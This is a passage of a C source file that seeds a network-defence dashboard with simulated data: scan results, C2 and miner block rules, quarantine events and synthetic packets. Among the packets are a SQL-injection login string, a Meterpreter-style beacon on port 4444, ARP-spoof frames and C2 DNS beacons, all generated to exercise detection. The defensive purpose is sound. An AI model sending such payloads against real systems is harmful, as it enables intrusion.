        demo_add_port(p, &n, 22, PORT_OPEN, "ssh", "OpenSSH", "8.9p1",
                      "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4", "SSH-2.0-OpenSSH_8.9p1",
                      1.12, 64, 0, 96, "Ubuntu Linux 22.04");
        demo_add_port(p, &n, 80, PORT_OPEN, "http", "Apache httpd", "2.4.49",
                      "Server: Apache/2.4.49 (Unix)", "HTTP/1.1 200 OK",
                      0.88, 64, 0, 95, "Linux");
        demo_add_port(p, &n, 443, PORT_OPEN, "https", "nginx", "1.24.0",
                      "TLSv1.3 | CN=prod-web-01.ashwire.lan", "HTTP/1.1 200 OK",
                      1.45, 64, 1, 94, "Linux");
        demo_add_port(p, &n, 3000, PORT_OPEN, "http", "Grafana", "11.1.0",
                      "Grafana Telemetry Dashboard", "HTTP/1.1 302 Found",
                      1.92, 64, 0, 92, "Linux");
        demo_add_port(p, &n, 6379, PORT_OPEN, "redis", "Redis", "6.2.5",
                      "NOAUTH disabled — internal cache", "+PONG",
                      0.74, 64, 0, 98, "Linux");
        demo_add_port(p, &n, 5432, PORT_FILTERED, "postgresql", "PostgreSQL", "",
                      "Firewall (iptables DROP)", "", 0.0, 64, 0, 0, "Linux");
        demo_finish_target("10.42.0.10", "Linux 5.15 (Ubuntu 22.04 LTS)", 94,
                           2.84, 362.5, p, n, 94);
    }

    /* Hedef 2: nas-vault-01 (10.42.0.15) — Samba + rsync kritik CVE */
    {
        PortResult p[8];
        int n = 0;
        demo_add_port(p, &n, 22, PORT_OPEN, "ssh", "OpenSSH", "9.2p1",
                      "SSH-2.0-OpenSSH_9.2p1", "SSH-2.0-OpenSSH_9.2p1",
                      1.34, 64, 0, 94, "Synology DSM");
        demo_add_port(p, &n, 80, PORT_OPEN, "http", "nginx", "1.22.0",
                      "DSM Web Yonetim (HTTP)", "HTTP/1.1 302 Found",
                      1.05, 64, 0, 91, "Linux");
        demo_add_port(p, &n, 443, PORT_OPEN, "https", "nginx", "1.22.0",
                      "TLSv1.3 | CN=nas-vault-01.lan", "HTTP/1.1 200 OK",
                      1.61, 64, 1, 93, "Linux");
        demo_add_port(p, &n, 445, PORT_OPEN, "microsoft-ds", "Samba", "4.13.5",
                      "SMBv3 | Workgroup: CORP-LAN", "Samba 4.13.5",
                      1.22, 64, 0, 97, "Linux");
        demo_add_port(p, &n, 873, PORT_OPEN, "rsync", "rsyncd", "3.2.4",
                      "Yedekleme modulu acik (@RSYNCD: 31.0)", "@RSYNCD: 31.0",
                      1.48, 64, 0, 95, "Linux");
        demo_finish_target("10.42.0.15", "Linux 4.4 (Synology DSM 7)", 91,
                           2.41, 415.0, p, n, 95);
    }

    /* Hedef 3: ci-runner-01 (10.42.0.35) — Docker + Jenkins kritik CVE */
    {
        PortResult p[8];
        int n = 0;
        demo_add_port(p, &n, 22, PORT_OPEN, "ssh", "OpenSSH", "9.6p1",
                      "SSH-2.0-OpenSSH_9.6p1 Debian", "SSH-2.0-OpenSSH_9.6p1",
                      0.96, 64, 0, 97, "Debian 12");
        demo_add_port(p, &n, 2375, PORT_OPEN, "docker", "Docker Engine", "26.0.1",
                      "Docker Remote API (TLS yok)", "HTTP/1.1 404 Not Found",
                      1.15, 64, 0, 95, "Linux");
        demo_add_port(p, &n, 8080, PORT_OPEN, "http", "Jenkins", "2.440",
                      "X-Jenkins: 2.440 | CI Pipeline", "HTTP/1.1 403 Forbidden",
                      1.78, 64, 0, 98, "Linux");
        demo_add_port(p, &n, 9090, PORT_FILTERED, "prometheus", "Prometheus", "",
                      "Dahili izleme portu (filtreli)", "", 0.0, 64, 0, 0, "Linux");
        demo_finish_target("10.42.0.35", "Linux 6.1 (Debian 12 Bookworm)", 96,
                           2.12, 471.2, p, n, 96);
    }

    /* Hedef 4: cam-lobby-02 (10.42.0.22) — IoT Kamera */
    {
        PortResult p[8];
        int n = 0;
        demo_add_port(p, &n, 22, PORT_OPEN, "ssh", "Dropbear", "2020.81",
                      "SSH-2.0-dropbear_2020.81", "SSH-2.0-dropbear_2020.81",
                      2.84, 64, 0, 93, "Embedded Linux");
        demo_add_port(p, &n, 80, PORT_OPEN, "http", "lighttpd", "1.4.55",
                      "Hikvision IP Camera Web UI", "HTTP/1.1 200 OK",
                      3.12, 64, 0, 90, "Embedded Linux");
        demo_add_port(p, &n, 554, PORT_OPEN, "rtsp", "RTSP", "1.0",
                      "Live video stream (H.264/RTSP)", "RTSP/1.0 200 OK",
                      2.45, 64, 0, 88, "Embedded Linux");
        demo_add_port(p, &n, 1883, PORT_OPEN, "mqtt", "Mosquitto", "2.0.15",
                      "IoT telemetry broker", "MQTT v3.1.1",
                      2.95, 64, 0, 92, "Embedded Linux");
        demo_finish_target("10.42.0.22", "Embedded Linux 3.18 (ARMv7 IoT)", 88,
                           3.05, 327.8, p, n, 96);
    }

    /* Hedef 5: gw-core-01 (10.42.0.1) — Gateway */
    {
        PortResult p[6];
        int n = 0;
        demo_add_port(p, &n, 22, PORT_OPEN, "ssh", "OpenSSH", "9.9p2",
                      "SSH-2.0-OpenSSH_9.9p2 (Guncel)", "SSH-2.0-OpenSSH_9.9p2",
                      0.42, 64, 0, 98, "RouterOS / Linux");
        demo_add_port(p, &n, 53, PORT_OPEN, "dns", "BIND", "9.18.18",
                      "Yerel DNS cozumleyici", "BIND 9.18.18",
                      0.38, 64, 0, 94, "Linux");
        demo_add_port(p, &n, 443, PORT_OPEN, "https", "nginx", "1.26.2",
                      "TLSv1.3 | Yonetim Arayuzu", "HTTP/1.1 200 OK",
                      0.55, 64, 1, 96, "Linux");
        demo_finish_target("10.42.0.1", "Linux 5.6 (MikroTik RouterOS 7)", 95,
                           1.64, 609.7, p, n, 97);
    }

    /* Offline CVE veritabanindan gercek CVE/CVSS eslestirmelerini hesapla! */
    portscan_recheck_vulns();
}

/* ==================================================================
 *   4. ARBITER (Blocklist, Rate Limiter, History) + ARP KES
 * ================================================================== */

static void demo_seed_arbiter_and_block(void) {
    unsigned char own_mac[6] = { 0x54, 0xE1, 0xAD, 0x10, 0x42, 0x05 };
    unsigned char gw_mac[6]  = { 0xD4, 0xCA, 0x6D, 0x10, 0x42, 0x01 };

    arbiter_set_iface("eth0");
    arbiter_set_own_mac(own_mac);
    arbiter_set_own_ip("10.42.0.5");
    arbiter_set_gateway_mac(gw_mac);
    arbiter_set_enabled(1);
    arbiter_fw_init();

    /* Kurallar (SİTELER & IP'LER) */
    arbiter_demo_seed_rule("10.42.0.199", "*.c2-relay.net",      ARB_MODE_BOTH,     148);
    arbiter_demo_seed_rule("10.42.0.199", "pool.minexmr.com",    ARB_MODE_BOTH,      94);
    arbiter_demo_seed_rule("10.42.0.199", "185.220.101.42",      ARB_MODE_RST,      212);
    arbiter_demo_seed_rule("10.42.0.22",  "telemetry.c2-relay.net", ARB_MODE_SINKHOLE, 63);
    arbiter_demo_seed_rule("10.42.0.64",  "*.tiktok.com",        ARB_MODE_BOTH,      87);
    arbiter_demo_seed_rule("10.42.0.88",  "*.torrent-hub.org",   ARB_MODE_BOTH,      41);
    arbiter_demo_seed_rule("*",           "ads.trackers.io",     ARB_MODE_SINKHOLE, 319);
    arbiter_demo_seed_rule("10.42.0.48",  "45.142.212.61",       ARB_MODE_RST,       19);

    /* Site Gozlemleri (HISTORY — DNS / TLS / HTTP / QUIC) */
    arbiter_demo_seed_obs("10.42.0.199", "x9k2m7p4q1v8z3.c2-relay.net", DOMAIN_KIND_DNS,  64, "185.220.101.42",  ARBITER_OBS_METHOD_DNS,  12);
    arbiter_demo_seed_obs("10.42.0.199", "pool.minexmr.com",            DOMAIN_KIND_SNI,  47, "45.142.212.61",   ARBITER_OBS_METHOD_SNI,  10);
    arbiter_demo_seed_obs("10.42.0.22",  "telemetry.c2-relay.net",      DOMAIN_KIND_DNS,  39, "185.220.101.42",  ARBITER_OBS_METHOD_DNS,   9);
    arbiter_demo_seed_obs("10.42.0.41",  "github.com",                  DOMAIN_KIND_SNI, 128, "140.82.121.4",    ARBITER_OBS_METHOD_SNI,  14);
    arbiter_demo_seed_obs("10.42.0.41",  "api.openai.com",              DOMAIN_KIND_SNI,  86, "104.18.32.47",    ARBITER_OBS_METHOD_SNI,  11);
    arbiter_demo_seed_obs("10.42.0.41",  "one.one.one.one",             DOMAIN_KIND_DNS,  94, "1.1.1.1",         ARBITER_OBS_METHOD_DNS,   8);
    arbiter_demo_seed_obs("10.42.0.72",  "www.youtube.com",             DOMAIN_KIND_QUIC,215, "142.250.187.174", ARBITER_OBS_METHOD_QUIC, 16);
    arbiter_demo_seed_obs("10.42.0.64",  "i.instagram.com",             DOMAIN_KIND_QUIC,104, "157.240.212.174", ARBITER_OBS_METHOD_QUIC, 12);
    arbiter_demo_seed_obs("10.42.0.64",  "v16.tiktok.com",              DOMAIN_KIND_SNI,  53, "23.215.104.18",   ARBITER_OBS_METHOD_SNI,   9);
    arbiter_demo_seed_obs("10.42.0.88",  "tracker.torrent-hub.org",     DOMAIN_KIND_DNS,  29, "91.198.174.192",  ARBITER_OBS_METHOD_DNS,   7);
    arbiter_demo_seed_obs("10.42.0.10",  "s3.eu-central-1.amazonaws.com", DOMAIN_KIND_SNI, 72, "52.94.236.248",  ARBITER_OBS_METHOD_SNI,  10);
    arbiter_demo_seed_obs("10.42.0.48",  "nas-vault-01.lan",            DOMAIN_KIND_HTTP, 41, "10.42.0.15",      ARBITER_OBS_METHOD_SNI,   8);
    arbiter_demo_seed_obs("10.42.0.48",  "ads.trackers.io",             DOMAIN_KIND_DNS, 112, "104.21.44.91",    ARBITER_OBS_METHOD_DNS,  11);
    arbiter_demo_seed_obs("10.42.0.35",  "registry-1.docker.io",        DOMAIN_KIND_SNI,  67, "52.94.236.248",   ARBITER_OBS_METHOD_SNI,   9);

    arbiter_demo_seed_stats(486, 392, 105, 1642, 14);

    /* Rate Limiter (tc/HTB) kurallari */
    arbiter_ratelimit_set("10.42.0.199", 512,   256);
    arbiter_ratelimit_set("10.42.0.72",  15000, 5000);
    arbiter_ratelimit_set("10.42.0.88",  10000, 2000);
    arbiter_ratelimit_set("10.42.0.48",  25000, 10000);

    /* ARP Kara Delik (KES) — saldirgan rogue cihaz karantinada */
    arp_block_set_context("eth0", "54:E1:AD:10:42:05", "10.42.0.1",
                          "D4:CA:6D:10:42:01", "10.42.0.5");
    arp_block_set("10.42.0.199", "02:DE:AD:99:19:90", 1);
}

/* ==================================================================
 *   5. AEGIS (Mini SOAR Playbooks, Onay Kuyrugu, Aktif TTL, Safelist)
 * ================================================================== */

static void demo_seed_aegis(void) {
    time_t now = time(NULL);

    AegisSafeEntry safe[3];
    memset(safe, 0, sizeof(safe));
    strncpy(safe[0].value, "10.42.0.1",  sizeof(safe[0].value) - 1);
    strncpy(safe[0].note,  "Omurga Ag Gecidi (Core GW)", sizeof(safe[0].note) - 1);
    strncpy(safe[1].value, "10.42.0.5",  sizeof(safe[1].value) - 1);
    strncpy(safe[1].note,  "Ashwire SOC Analist Istasyonu", sizeof(safe[1].note) - 1);
    strncpy(safe[2].value, "10.42.0.15", sizeof(safe[2].value) - 1);
    strncpy(safe[2].note,  "Yedekleme NAS (Otomatik KES muaf)", sizeof(safe[2].note) - 1);

    AegisEvent evs[7];
    memset(evs, 0, sizeof(evs));

    /* 1. Aktif Karantina (canli TTL geri sayimi: 4 dk 40 sn) */
    evs[0].created_ts = now - 20;
    evs[0].expires_ts = now + 280;
    evs[0].status = AEGIS_EV_ACTIVE;
    evs[0].rule_id = 1;
    strncpy(evs[0].rule_name, "ARP Spoof / MITM Quarantine", sizeof(evs[0].rule_name) - 1);
    evs[0].trigger = AEGIS_TRG_IDS_ALERT;
    evs[0].actions = AEGIS_ACT_ARP_BLOCK | AEGIS_ACT_PCAP_REC;
    evs[0].applied_actions = AEGIS_ACT_ARP_BLOCK;
    strncpy(evs[0].target_ip,  "10.42.0.199",       sizeof(evs[0].target_ip) - 1);
    strncpy(evs[0].target_mac, "02:DE:AD:99:19:90", sizeof(evs[0].target_mac) - 1);
    strncpy(evs[0].pcap_path,  "/tmp/aegis_10_42_0_199_demo.pcap", sizeof(evs[0].pcap_path) - 1);
    strncpy(evs[0].detail,     "ARP Spoof / MITM Attack (CRITICAL, 98% conf)", sizeof(evs[0].detail) - 1);
    strncpy(evs[0].outcome,    "ARP CUT + forensic PCAP recording started", sizeof(evs[0].outcome) - 1);

    /* 2. Aktif Hiz Limiti + Watchlist (canli TTL geri sayimi: 3 dk 50 sn) */
    evs[1].created_ts = now - 70;
    evs[1].expires_ts = now + 230;
    evs[1].status = AEGIS_EV_ACTIVE;
    evs[1].rule_id = 2;
    strncpy(evs[1].rule_name, "Port Scan & Brute Force Brake", sizeof(evs[1].rule_name) - 1);
    evs[1].trigger = AEGIS_TRG_IDS_ALERT;
    evs[1].actions = AEGIS_ACT_RATE_LIMIT | AEGIS_ACT_WATCHLIST;
    evs[1].applied_actions = AEGIS_ACT_RATE_LIMIT;
    evs[1].rl_down_kbps = 512;
    evs[1].rl_up_kbps = 256;
    strncpy(evs[1].target_ip,  "10.42.0.199",       sizeof(evs[1].target_ip) - 1);
    strncpy(evs[1].target_mac, "02:DE:AD:99:19:90", sizeof(evs[1].target_mac) - 1);
    strncpy(evs[1].detail,     "SSH Brute Force + SYN Port Scan (96 ports)", sizeof(evs[1].detail) - 1);
    strncpy(evs[1].outcome,    "Rate Limit (512/256 kbit) + Watchlist", sizeof(evs[1].outcome) - 1);

    /* 3. Onay Kuyrugu #1 */
    evs[2].created_ts = now - 45;
    evs[2].expires_ts = 0;
    evs[2].status = AEGIS_EV_PENDING;
    evs[2].rule_id = 5;
    strncpy(evs[2].rule_name, "Suspicious / Miner Domain Block", sizeof(evs[2].rule_name) - 1);
    evs[2].trigger = AEGIS_TRG_DOMAIN;
    evs[2].actions = AEGIS_ACT_ARBITER_BLK;
    strncpy(evs[2].target_ip,  "10.42.0.22",        sizeof(evs[2].target_ip) - 1);
    strncpy(evs[2].target_mac, "C0:56:E3:10:42:22", sizeof(evs[2].target_mac) - 1);
    strncpy(evs[2].domain,     "telemetry.c2-relay.net", sizeof(evs[2].domain) - 1);
    strncpy(evs[2].detail,     "IoT camera periodic C2 DNS beacon detected", sizeof(evs[2].detail) - 1);
    strncpy(evs[2].outcome,    "Awaiting analyst approval (ARBITER DNS+RST)", sizeof(evs[2].outcome) - 1);

    /* 4. Onay Kuyrugu #2 */
    evs[3].created_ts = now - 95;
    evs[3].expires_ts = 0;
    evs[3].status = AEGIS_EV_PENDING;
    evs[3].rule_id = 2;
    strncpy(evs[3].rule_name, "Port Scan & Brute Force Brake", sizeof(evs[3].rule_name) - 1);
    evs[3].trigger = AEGIS_TRG_IDS_ALERT;
    evs[3].actions = AEGIS_ACT_RATE_LIMIT | AEGIS_ACT_WATCHLIST;
    evs[3].rl_down_kbps = 1000;
    evs[3].rl_up_kbps = 500;
    strncpy(evs[3].target_ip,  "10.42.0.22",        sizeof(evs[3].target_ip) - 1);
    strncpy(evs[3].target_mac, "C0:56:E3:10:42:22", sizeof(evs[3].target_mac) - 1);
    strncpy(evs[3].detail,     "Slow (Stealth) Port Scan -> 10.42.0.15", sizeof(evs[3].detail) - 1);
    strncpy(evs[3].outcome,    "Awaiting analyst approval (1000/500 kbit)", sizeof(evs[3].outcome) - 1);

    /* 5. Beyaz Liste Korumasi (Safelist engelledi) */
    evs[4].created_ts = now - 160;
    evs[4].status = AEGIS_EV_BLOCKED_SAFE;
    evs[4].rule_id = 4;
    strncpy(evs[4].rule_name, "Critical CVE & Risky Port", sizeof(evs[4].rule_name) - 1);
    evs[4].trigger = AEGIS_TRG_SONAR_CVE;
    evs[4].actions = AEGIS_ACT_WATCHLIST | AEGIS_ACT_NOTIFY;
    strncpy(evs[4].target_ip,  "10.42.0.15",        sizeof(evs[4].target_ip) - 1);
    strncpy(evs[4].target_mac, "00:11:32:10:42:15", sizeof(evs[4].target_mac) - 1);
    strncpy(evs[4].detail,     "Samba 4.13.5 (CVE-2021-44142, CVSS 9.9)", sizeof(evs[4].detail) - 1);
    strncpy(evs[4].outcome,    "Safelist protection: quarantine prevented", sizeof(evs[4].outcome) - 1);

    /* 6. Simule Edilmis Olay */
    evs[5].created_ts = now - 240;
    evs[5].status = AEGIS_EV_SIMULATED;
    evs[5].rule_id = 4;
    strncpy(evs[5].rule_name, "Critical CVE & Risky Port", sizeof(evs[5].rule_name) - 1);
    evs[5].trigger = AEGIS_TRG_SONAR_CVE;
    evs[5].actions = AEGIS_ACT_WATCHLIST | AEGIS_ACT_NOTIFY;
    strncpy(evs[5].target_ip,  "10.42.0.10",        sizeof(evs[5].target_ip) - 1);
    strncpy(evs[5].target_mac, "00:1B:21:10:42:10", sizeof(evs[5].target_mac) - 1);
    strncpy(evs[5].detail,     "Apache 2.4.49 + OpenSSH 8.9p1 (CVSS 9.8)", sizeof(evs[5].detail) - 1);
    strncpy(evs[5].outcome,    "Dry-Run simulation: watchlist + alert", sizeof(evs[5].outcome) - 1);

    /* 7. Geri Alinmis Olay */
    evs[6].created_ts = now - 420;
    evs[6].status = AEGIS_EV_REVERTED;
    evs[6].rule_id = 3;
    strncpy(evs[6].rule_name, "New Device Watch + SONAR", sizeof(evs[6].rule_name) - 1);
    evs[6].trigger = AEGIS_TRG_NEW_DEVICE;
    evs[6].actions = AEGIS_ACT_WATCHLIST | AEGIS_ACT_SONAR_SCAN;
    evs[6].applied_actions = AEGIS_ACT_WATCHLIST;
    strncpy(evs[6].target_ip,  "10.42.0.88",        sizeof(evs[6].target_ip) - 1);
    strncpy(evs[6].target_mac, "64:CC:2E:10:42:88", sizeof(evs[6].target_mac) - 1);
    strncpy(evs[6].detail,     "New MAC after baseline: guest-android", sizeof(evs[6].detail) - 1);
    strncpy(evs[6].outcome,    "Reverted: guest device verified", sizeof(evs[6].outcome) - 1);

    /* Olaylar eskiden yeniye dizilir -> AEGIS en yeniyi (AKTIF/ONAY) en ustte gosterir */
    AegisEvent ordered[7];
    for (int i = 0; i < 7; i++) ordered[i] = evs[6 - i];

    uint32_t trigs[6] = { 3, 5, 2, 4, 6, 1 };
    aegis_demo_seed_state(AEGIS_MODE_APPROVAL, ordered, 7, safe, 3,
                          trigs, 6, 21, 9, 3, 2);
}

/* ==================================================================
 *   6. DOSSIER Analist Notlari (Bellek ici, diske yazmaz)
 * ================================================================== */

static void demo_seed_dossier_notes(void) {
    dossier_set_note("02:DE:AD:99:19:90", "QUARANTINE / ROGUE",
                     "Unauthorized host detected; active ARP spoof, SYN scan, and C2 DNS tunneling. Isolated by AEGIS.");
    dossier_set_note("00:1B:21:10:42:10", "CRITICAL PROD SERVER",
                     "Apache 2.4.49 and OpenSSH 8.9p1 pending emergency patch. WAF mitigation active.");
    dossier_set_note("00:11:32:10:42:15", "BACKUP VAULT",
                     "DSM update for Samba 4.13.5 CVE-2021-44142 scheduled for weekend maintenance window.");
    dossier_set_note("C0:56:E3:10:42:22", "ISOLATED IOT",
                     "Lobby IP camera triggered external C2 DNS queries; IoT VLAN egress ACL restricted.");
    dossier_set_note("0C:C4:7A:10:42:35", "CI/CD INFRA",
                     "Restrict Docker TCP 2375 to TLS + internal build subnet only.");
}

/* ==================================================================
 *   7. ATLAS Dis Hedef GeoIP / ASN / PTR + Baslangic Canli Paketleri
 * ================================================================== */

static void demo_seed_atlas_geo(void) {
    atlas_demo_seed_geo("140.82.121.4",    "github.com",                    "lb-140-82-121-4-fra.github.com",
                        "United States", "San Francisco", "GitHub Inc.", "AS36459 GitHub", "GitHub");
    atlas_demo_seed_geo("1.1.1.1",         "one.one.one.one",               "one.one.one.one",
                        "United States", "Los Angeles", "Cloudflare Inc.", "AS13335 Cloudflare", "Cloudflare");
    atlas_demo_seed_geo("104.18.32.47",    "api.openai.com",                "edge-openai.cloudflare.net",
                        "United States", "San Jose", "Cloudflare / OpenAI", "AS13335 Cloudflare", "OpenAI");
    atlas_demo_seed_geo("142.250.187.174", "www.youtube.com",               "fra24s06-in-f14.1e100.net",
                        "Germany", "Frankfurt", "Google LLC", "AS15169 Google", "Google / YouTube");
    atlas_demo_seed_geo("185.220.101.42",  "c2-relay.net",                  "exit-42.c2-relay.net",
                        "Netherlands", "Amsterdam", "Offshore Transit BV", "AS205100 Bulletproof", "Suspicious C2");
    atlas_demo_seed_geo("52.94.236.248",   "s3.eu-central-1.amazonaws.com", "s3-eu-central-1.amazonaws.com",
                        "Germany", "Frankfurt", "Amazon.com Inc.", "AS16509 Amazon AWS", "AWS");
    atlas_demo_seed_geo("157.240.212.174", "i.instagram.com",               "edge-star-mini.facebook.com",
                        "Ireland", "Dublin", "Meta Platforms Inc.", "AS32934 Meta", "Meta");
    atlas_demo_seed_geo("45.142.212.61",   "pool.minexmr.com",              "stratum-eu.minexmr.com",
                        "Finland", "Helsinki", "Krypton Hosting", "AS209588 Mining", "Crypto Pool");
}

static void demo_emit_scenario_packet(int step, double ts) {
    const char *gw_mac  = "D4:CA:6D:10:42:01";
    const char *web_mac = "00:1B:21:10:42:10";
    const char *nas_mac = "00:11:32:10:42:15";
    const char *cam_mac = "C0:56:E3:10:42:22";
    const char *ci_mac  = "0C:C4:7A:10:42:35";
    const char *dev_mac = "A4:83:E7:10:42:41";
    const char *win_mac = "3C:D9:2B:10:42:48";
    const char *iph_mac = "F0:18:98:10:42:64";
    const char *tv_mac  = "8C:79:F5:10:42:72";
    const char *and_mac = "64:CC:2E:10:42:88";
    const char *att_mac = "02:DE:AD:99:19:90";

    switch (step % 18) {
    case 0:
        inject_tls_sni_frame(dev_mac, gw_mac, "10.42.0.41", "140.82.121.4",
                             52100 + (step % 400), 443, "github.com", ts);
        break;
    case 1:
        inject_dns_frame(att_mac, gw_mac, "10.42.0.199", "185.220.101.42",
                         53800 + (step % 200), 53, "x9k2m7p4q1v8z3.c2-relay.net",
                         0, NULL, ts);
        arbiter_demo_bump_hit(0, 1, 0);
        break;
    case 2:
        inject_tls_sni_frame(tv_mac, gw_mac, "10.42.0.72", "142.250.187.174",
                             54100 + (step % 300), 443, "www.youtube.com", ts);
        break;
    case 3:
        inject_tcp_frame(att_mac, web_mac, "10.42.0.199", "10.42.0.10",
                         41000 + (step % 900), 22 + (step % 50) * 17, 0x02 /* SYN */,
                         NULL, 0, ts);
        break;
    case 4:
        inject_tls_sni_frame(dev_mac, gw_mac, "10.42.0.41", "104.18.32.47",
                             55300 + (step % 200), 443, "api.openai.com", ts);
        break;
    case 5:
        inject_http_frame(win_mac, nas_mac, "10.42.0.48", "10.42.0.15",
                          59200 + (step % 100), 80, "nas-vault-01.lan",
                          "/api/v2/backup/status", ts);
        break;
    case 6:
        inject_dns_frame(dev_mac, gw_mac, "10.42.0.41", "1.1.1.1",
                         51200 + (step % 300), 53, "api.github.com", 0, NULL, ts);
        break;
    case 7:
        inject_dns_frame(gw_mac, dev_mac, "1.1.1.1", "10.42.0.41",
                         53, 51200 + (step % 300), "api.github.com", 1, "140.82.121.4", ts);
        break;
    case 8:
        inject_tls_sni_frame(iph_mac, gw_mac, "10.42.0.64", "157.240.212.174",
                             56200 + (step % 250), 443, "i.instagram.com", ts);
        break;
    case 9:
        inject_tcp_frame(att_mac, web_mac, "10.42.0.199", "10.42.0.10",
                         51492, 4444, 0x18,
                         (const unsigned char *)"\x00\x00\x00\x14meterpreter_beacon", 22, ts);
        break;
    case 10:
        inject_tls_sni_frame(web_mac, gw_mac, "10.42.0.10", "52.94.236.248",
                             49100 + (step % 300), 443, "s3.eu-central-1.amazonaws.com", ts);
        break;
    case 11:
        inject_dns_frame(cam_mac, gw_mac, "10.42.0.22", "185.220.101.42",
                         51990, 53, "telemetry.c2-relay.net", 0, NULL, ts);
        arbiter_demo_bump_hit(3, 1, 0);
        break;
    case 12:
        inject_tcp_frame(ci_mac, web_mac, "10.42.0.35", "10.42.0.10",
                         46200 + (step % 200), 22, 0x18,
                         (const unsigned char *)"SSH-2.0-OpenSSH_9.6p1\r\n", 23, ts);
        break;
    case 13:
        inject_arp_frame(att_mac, "FF:FF:FF:FF:FF:FF", "10.42.0.1", "10.42.0.10", 2, ts);
        break;
    case 14:
        inject_tls_sni_frame(att_mac, gw_mac, "10.42.0.199", "45.142.212.61",
                             58400 + (step % 150), 443, "pool.minexmr.com", ts);
        arbiter_demo_bump_hit(1, 0, 0);
        break;
    case 15:
        inject_icmp_frame(dev_mac, web_mac, "10.42.0.41", "10.42.0.10", 8, ts);
        break;
    case 16:
        inject_http_frame(att_mac, web_mac, "10.42.0.199", "10.42.0.10",
                          48920 + (step % 100), 80, "prod-web-01.lan",
                          "/login?user=admin'+OR+1=1--", ts);
        break;
    case 17:
        inject_dns_frame(and_mac, gw_mac, "10.42.0.88", "1.1.1.1",
                         53410 + (step % 100), 53, "tracker.torrent-hub.org", 0, NULL, ts);
        arbiter_demo_bump_hit(5, 1, 0);
        break;
    }
}

static void demo_seed_initial_packets(void) {
    full_monitor_demo_set_active(1, "eth0", "54:E1:AD:10:42:05", "10.42.0.5");

    double now = (double)time(NULL);
    /* 90 baslangic paketi (son 45 sn'ye yayilmis gercek dissected kareler) */
    for (int i = 0; i < 90; i++) {
        demo_emit_scenario_packet(i, now - (90 - i) * 0.45);
    }
}

/* ==================================================================
 *   Public Lifecycle
 * ================================================================== */

static void demo_seed_storage_history(void) {
    if (!storage_is_ready()) return;
    time_t now = time(NULL);

    /* Historical devices & IP lease changes in :memory: DB */
    storage_upsert_device("D4:CA:6D:10:42:01", "10.42.0.1",  "gw-core-01",   "MikroTik",        "RouterOS 7",   "Gateway",      now - 86400 * 14);
    storage_upsert_device("00:1B:21:10:42:10", "10.42.0.10", "prod-web-01",  "Intel Corporate", "Ubuntu 22.04", "Server",       now - 86400 * 12);
    storage_upsert_device("00:11:32:10:42:15", "10.42.0.15", "nas-vault-01", "Synology Inc.",   "Linux 5.10",   "NAS",          now - 86400 * 12);
    storage_upsert_device("C0:56:E3:10:42:22", "10.42.0.29", "cam-lobby-02", "Hikvision Digital","Embedded Linux","IoT / Camera", now - 86400 * 7);
    storage_upsert_device("C0:56:E3:10:42:22", "10.42.0.22", "cam-lobby-02", "Hikvision Digital","Embedded Linux","IoT / Camera", now - 3600 * 2);
    storage_upsert_device("02:DE:AD:99:19:90", "10.42.0.184","rogue-kali-99","Randomized MAC",  "Kali Linux",   "Unknown",      now - 86400 * 1);
    storage_upsert_device("02:DE:AD:99:19:90", "10.42.0.199","rogue-kali-99","Randomized MAC",  "Kali Linux",   "Unknown",      now - 600);

    /* Baseline + follow-up SONAR scans to demonstrate Attack Surface Diff */
    StoragePortEntry base_web[3] = {
        { 22,  "tcp", "ssh",   "OpenSSH",      "8.9p1",  3 },
        { 80,  "tcp", "http",  "Apache httpd", "2.4.49", 5 },
        { 443, "tcp", "https", "nginx",        "1.24.0", 2 }
    };
    storage_save_sonar_scan("10.42.0.10", "Linux 5.15 (Ubuntu 22.04 LTS)", base_web, 3, 10, NULL);

    StoragePortEntry new_web[5] = {
        { 22,   "tcp", "ssh",   "OpenSSH",      "8.9p1",  3 },
        { 80,   "tcp", "http",  "Apache httpd", "2.4.49", 5 },
        { 443,  "tcp", "https", "nginx",        "1.24.0", 2 },
        { 3000, "tcp", "http",  "Grafana",      "11.1.0", 1 },
        { 6379, "tcp", "redis", "Redis",        "6.2.5",  4 }
    };
    storage_save_sonar_scan("10.42.0.10", "Linux 5.15 (Ubuntu 22.04 LTS)", new_web, 5, 15, NULL);

    StoragePortEntry base_cam[3] = {
        { 22,  "tcp", "ssh",  "Dropbear",  "2020.81", 1 },
        { 80,  "tcp", "http", "lighttpd",  "1.4.55",  2 },
        { 554, "tcp", "rtsp", "RTSP",      "1.0",     0 }
    };
    storage_save_sonar_scan("10.42.0.22", "Embedded Linux 3.18 (ARMv7 IoT)", base_cam, 3, 3, NULL);
    StoragePortEntry new_cam[4] = {
        { 22,   "tcp", "ssh",  "Dropbear",  "2020.81", 1 },
        { 80,   "tcp", "http", "lighttpd",  "1.4.55",  2 },
        { 554,  "tcp", "rtsp", "RTSP",      "1.0",     0 },
        { 1883, "tcp", "mqtt", "Mosquitto", "2.0.15",  2 }
    };
    storage_save_sonar_scan("10.42.0.22", "Embedded Linux 3.18 (ARMv7 IoT)", new_cam, 4, 5, NULL);

    /* Archived 30-day WARDEN alerts */
    storage_save_alert(now - 86400 * 5, "ARP Spoof / MITM Attack", "10.42.0.199", "10.42.0.1",
                       0, 0, "CRITICAL", 97.0, 98, 2, "Confirmed rogue host", "", "Forged ARP reply for gateway");
    storage_save_alert(now - 86400 * 3, "DNS Tunneling / DGA (C2)", "10.42.0.22", "185.220.101.42",
                       51990, 53, "CRITICAL", 91.0, 91, 1, "", "", "High-entropy subdomain exfiltration");
    storage_save_alert(now - 86400 * 2, "SSH Brute Force Attack", "10.42.0.199", "10.42.0.10",
                       55204, 22, "HIGH", 84.0, 88, 2, "", "", "42 failed auth bursts in 10s");
    storage_save_alert(now - 3600 * 4, "Cleartext Credentials (HTTP Basic)", "10.42.0.48", "10.42.0.15",
                       59210, 80, "HIGH", 76.0, 96, 1, "", "", "HTTP Basic Authorization header over port 80");
    storage_save_alert(now - 1800, "Slow (Stealth) Port Scan", "10.42.0.22", "10.42.0.15",
                       47220, 445, "MEDIUM", 64.0, 74, 0, "", "", "28 distinct ports probed over 180s");
}

static void demo_seed_telemetry(void) {
    telemetry_record_flow("10.42.0.199", 54120, "185.220.101.4", 443, 6, IDS_DIR_OUTBOUND,
                          142, 68400, "agent:rogue-kali", "ncat", 4812, "kali", "ESTAB", 1);
    telemetry_record_flow("10.42.0.41", 51890, "10.42.0.15", 445, 6, IDS_DIR_LATERAL,
                          84, 49152, "agent:dev-ws-01", "smbclient", 3102, "dev", "ESTAB", 0);
